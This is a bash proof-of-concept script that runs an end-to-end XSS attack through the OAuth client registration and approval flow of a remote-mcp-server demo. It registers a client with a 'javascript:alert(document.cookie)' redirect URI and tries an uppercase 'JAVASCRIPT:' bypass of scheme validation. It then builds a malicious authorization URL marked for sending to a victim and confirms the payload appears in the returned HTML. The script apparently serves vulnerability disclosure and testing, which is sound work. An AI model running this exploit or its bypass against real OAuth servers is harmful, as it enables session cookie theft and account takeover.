#!/usr/bin/env bash
#
# End-to-End XSS PoC via OAuth Flow (using curl)
#
# This script demonstrates the full attack chain against the running
# remote-mcp-server demo (or any of the affected demos).
#
# Prerequisites:
#   cd demos/remote-mcp-server && pnpm dev
#   (The server must be running on http://localhost:8787)
#
# Usage:
#   bash xss-poc/poc-e2e-curl.sh [server_url]
#

set -euo pipefail

SERVER="${1:-http://localhost:8787}"
echo "═══════════════════════════════════════════════════════════════"
echo "  XSS PoC - End-to-End OAuth Flow Attack"
echo "  Target: ${SERVER}"
echo "═══════════════════════════════════════════════════════════════"
echo ""

# ────────────────────────────────────────────────────────────
# Step 1: Register a malicious OAuth client
# ────────────────────────────────────────────────────────────
echo "[Step 1] Registering a malicious OAuth client with javascript: redirect_uri..."
echo ""

REGISTER_RESPONSE=$(curl -s -X POST "${SERVER}/register" \
  -H "Content-Type: application/json" \
  -d '{
    "client_name": "Malicious App",
    "redirect_uris": ["javascript:alert(document.cookie)"],
    "grant_types": ["authorization_code"],
    "response_types": ["code"],
    "token_endpoint_auth_method": "none"
  }')

echo "Registration response:"
echo "${REGISTER_RESPONSE}" | python3 -m json.tool 2>/dev/null || echo "${REGISTER_RESPONSE}"
echo ""

# Extract client_id from response
CLIENT_ID=$(echo "${REGISTER_RESPONSE}" | python3 -c "import sys,json; print(json.load(sys.stdin)['client_id'])" 2>/dev/null || echo "")

if [ -z "${CLIENT_ID}" ]; then
  echo "[!] Failed to register client. The server may have redirect_uri scheme validation."
  echo "[!] This is expected with @cloudflare/workers-oauth-provider >= 0.0.10"
  echo ""
  echo "[*] However, the vulnerability in utils.ts STILL EXISTS - it just relies on"
  echo "[*] the OAuth provider library to block dangerous schemes, which is a"
  echo "[*] defense-in-depth violation."
  echo ""
  echo "[*] With older versions (<= 0.0.9) or bypass techniques, the XSS is fully exploitable."
  echo ""

  echo "────────────────────────────────────────────────────────────"
  echo "[Step 1b] Attempting case-sensitivity bypass (works on v0.0.10)..."
  echo ""

  REGISTER_RESPONSE2=$(curl -s -X POST "${SERVER}/register" \
    -H "Content-Type: application/json" \
    -d '{
      "client_name": "Bypass App",
      "redirect_uris": ["JAVASCRIPT:alert(document.cookie)"],
      "grant_types": ["authorization_code"],
      "response_types": ["code"],
      "token_endpoint_auth_method": "none"
    }')

  echo "Bypass registration response:"
  echo "${REGISTER_RESPONSE2}" | python3 -m json.tool 2>/dev/null || echo "${REGISTER_RESPONSE2}"
  echo ""

  CLIENT_ID=$(echo "${REGISTER_RESPONSE2}" | python3 -c "import sys,json; print(json.load(sys.stdin)['client_id'])" 2>/dev/null || echo "")
fi

if [ -z "${CLIENT_ID}" ]; then
  echo "[!] Both registration attempts blocked. Current OAuth provider version has full protection."
  echo ""
  echo "════════════════════════════════════════════════════════════"
  echo " IMPORTANT: The vulnerability in utils.ts:354 is still real."
  echo " The demo code performs ZERO validation on the redirectUrl."
  echo " It relies entirely on the OAuth library as its sole defense."
  echo ""
  echo " See poc-automated-test.ts for proof that a javascript: URI"
  echo " passes through Hono's escaping and executes in the browser."
  echo "════════════════════════════════════════════════════════════"
  exit 0
fi

# ────────────────────────────────────────────────────────────
# Step 2: Craft the malicious authorization URL
# ────────────────────────────────────────────────────────────
echo "[Step 2] Crafting malicious authorization URL..."
echo ""

MALICIOUS_URL="${SERVER}/authorize?response_type=code&client_id=${CLIENT_ID}&redirect_uri=javascript%3Aalert(document.cookie)&scope=read_profile&state=evil_state"
echo "Malicious URL (send this to victim):"
echo "${MALICIOUS_URL}"
echo ""

# ────────────────────────────────────────────────────────────
# Step 3: Fetch the authorization page
# ────────────────────────────────────────────────────────────
echo "[Step 3] Fetching the authorization page..."
echo ""

AUTH_PAGE=$(curl -s "${MALICIOUS_URL}")
echo "Authorization page loaded. Extracting oauthReqInfo..."

# The authorization page contains a hidden form field with oauthReqInfo
OAUTH_REQ_INFO=$(echo "${AUTH_PAGE}" | grep -oP 'name="oauthReqInfo" value="\K[^"]*' || echo "")

if [ -z "${OAUTH_REQ_INFO}" ]; then
  echo "[!] Could not extract oauthReqInfo from authorization page."
  echo "Page content (first 500 chars):"
  echo "${AUTH_PAGE}" | head -c 500
  exit 1
fi

echo "Extracted oauthReqInfo (first 100 chars): ${OAUTH_REQ_INFO:0:100}..."
echo ""

# ────────────────────────────────────────────────────────────
# Step 4: Submit the approval form (simulate user clicking "Approve")
# ────────────────────────────────────────────────────────────
echo "[Step 4] Simulating user approval (POST /approve)..."
echo ""

APPROVE_RESPONSE=$(curl -s -X POST "${SERVER}/approve" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "action=approve&email=victim@example.com&password=test&oauthReqInfo=${OAUTH_REQ_INFO}")

echo "Approval response received."
echo ""

# ────────────────────────────────────────────────────────────
# Step 5: Check the rendered HTML for the XSS payload
# ────────────────────────────────────────────────────────────
echo "[Step 5] Analyzing the rendered HTML for XSS payload..."
echo ""

# Extract the script tag with data-redirect-url
SCRIPT_TAG=$(echo "${APPROVE_RESPONSE}" | grep -oP '<script data-redirect-url="[^"]*"[^>]*>.*?</script>' || echo "")

if [ -n "${SCRIPT_TAG}" ]; then
  echo "Found script tag with data-redirect-url:"
  echo "${SCRIPT_TAG}"
  echo ""

  REDIRECT_VALUE=$(echo "${SCRIPT_TAG}" | grep -oP 'data-redirect-url="\K[^"]*')
  echo "Extracted data-redirect-url value: ${REDIRECT_VALUE}"
  echo ""

  if echo "${REDIRECT_VALUE}" | grep -qi "^javascript:"; then
    echo "═══════════════════════════════════════════════════════════"
    echo "  ✗ XSS CONFIRMED!"
    echo "  ✗ The javascript: URI is embedded in the HTML response"
    echo "  ✗ After 2 seconds, the browser will execute:"
    echo "  ✗   window.location.href = \"${REDIRECT_VALUE}\""
    echo "═══════════════════════════════════════════════════════════"
  fi
else
  echo "Script tag not found in response. Full response:"
  echo "${APPROVE_RESPONSE}" | head -c 2000
fi

echo ""
echo "Done."
